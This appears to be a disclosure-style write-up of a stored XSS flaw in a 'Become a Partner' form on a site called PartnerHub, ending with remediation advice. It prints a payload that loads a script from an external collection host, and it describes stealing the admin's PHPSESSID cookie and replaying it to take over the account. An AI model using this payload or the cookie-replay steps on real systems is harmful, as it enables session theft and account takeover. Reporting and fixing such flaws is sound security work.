## Title
Stored XSS in PartnerHub Become a Partner Form Leads to Admin Session Hijacking and Account Takeover

## OWASP - Vulnerability
OWASP Top 10 2025 - A05 Injection

## Description
A Stored Cross-Site Scripting (`XSS`) vulnerability exists in the Become a Partner form at `https://partnerhub.pwnedbox.site/`. User input submitted to the `Company Name, Name, SKillset and Desc` fields is stored and rendered in the admin panel without context-aware output encoding. An unauthenticated attacker can submit an external script payload that fires when an administrator views the enquiry, capturing the admin's `PHPSESSID` and allowing full admin account takeover.

## Vulnerable Endpoint
`https://partnerhub.pwnedbox.site/`

## Payload Used
```
  '"><script src=https://xss.report/c/cybrnoob></script>
```

## POC / Steps to Reproduce
1. Interact with the interface at `https://partnerhub.pwnedbox.site/` and submit the payloads at the `Become a Partner` form as seen below
    <img width="960" height="540" alt="SCR-20261130-rmzh" src="https://github.com/user-attachments/assets/9852c478-cc06-4122-bd36-6f98d72ece60" />
    <img width="960" height="540" alt="SCR-20261130-rmzs" src="https://github.com/user-attachments/assets/18f0cc93-952d-495b-ad16-765525b701f2" />

2. Login to the admin panel to view the submitted enquiry and see if the payload is reflected in the source code.
  - Here it can be seen that it reflects in four input boxes.
    <img width="960" height="540" alt="SCR-20261130-rnfz" src="https://github.com/user-attachments/assets/849ef2c6-783e-432d-a16e-cfec26a9ab12" />
    <img width="960" height="540" alt="SCR-20261130-rngq" src="https://github.com/user-attachments/assets/b767ea3f-c119-49c4-8dd3-c30129a51c0b" />
    <img width="960" height="540" alt="SCR-20261130-rnhy" src="https://github.com/user-attachments/assets/ba7a4c36-7372-4877-8c01-c98c61695047" />

3. The payload includes a callback to the attacker controlled domain wherein the captured session content will be displayed.
    <img width="960" height="540" alt="SCR-20261130-rnkq" src="https://github.com/user-attachments/assets/f5ae9bd6-019d-4637-baa2-1c3c6dc9db7b" />

4. Using the `PHPSESSID` captured at the attacker controlled domain, try to login to the admin panel.
  - Here we open an incognito window and successfully login to the admin account using the captured cookie
    <img width="960" height="540" alt="SCR-20261130-rnou" src="https://github.com/user-attachments/assets/519e3c90-8722-42c6-9e7e-5f3464471757" />
    <img width="960" height="540" alt="SCR-20261130-rnrd" src="https://github.com/user-attachments/assets/0051fe01-1283-498c-8d56-c2eb8b40852b" />

5. With the captured admin session, the attacker has full administrative access to the application, including viewing, modifying, or exfiltrating all stored content and any other data available to the admin role.

## Impact / Risk
1. An attacker can steal session cookies and impersonate any user who views the stored content.
2. Malicious script can display fake login forms, steal credentials, or perform administrative actions in the CMS origin.
3. The script can redirect users, alter page content, or perform actions on their behalf.

## Recommendation
1. Never trust any user input. Treat all parameters as untrusted.
2. Sanitize the input and remove HTML tags server-side instead of relying on a case-sensitive blocklist.
3. Apply context-aware HTML encoding on output so reflected input is rendered as text and never as executable markup.
4. For inline scripts, use JSON encoding plus HTML-safe escaping of <, >, &, ', and ".
5. Set the PHPSESSID cookie with HttpOnly, Secure, and SameSite=Strict/Lax so it cannot be read via JavaScript.
6. Use a vetted encoding library, add a restrictive Content Security Policy, and set HttpOnly and SameSite on session cookies as defense in depth.
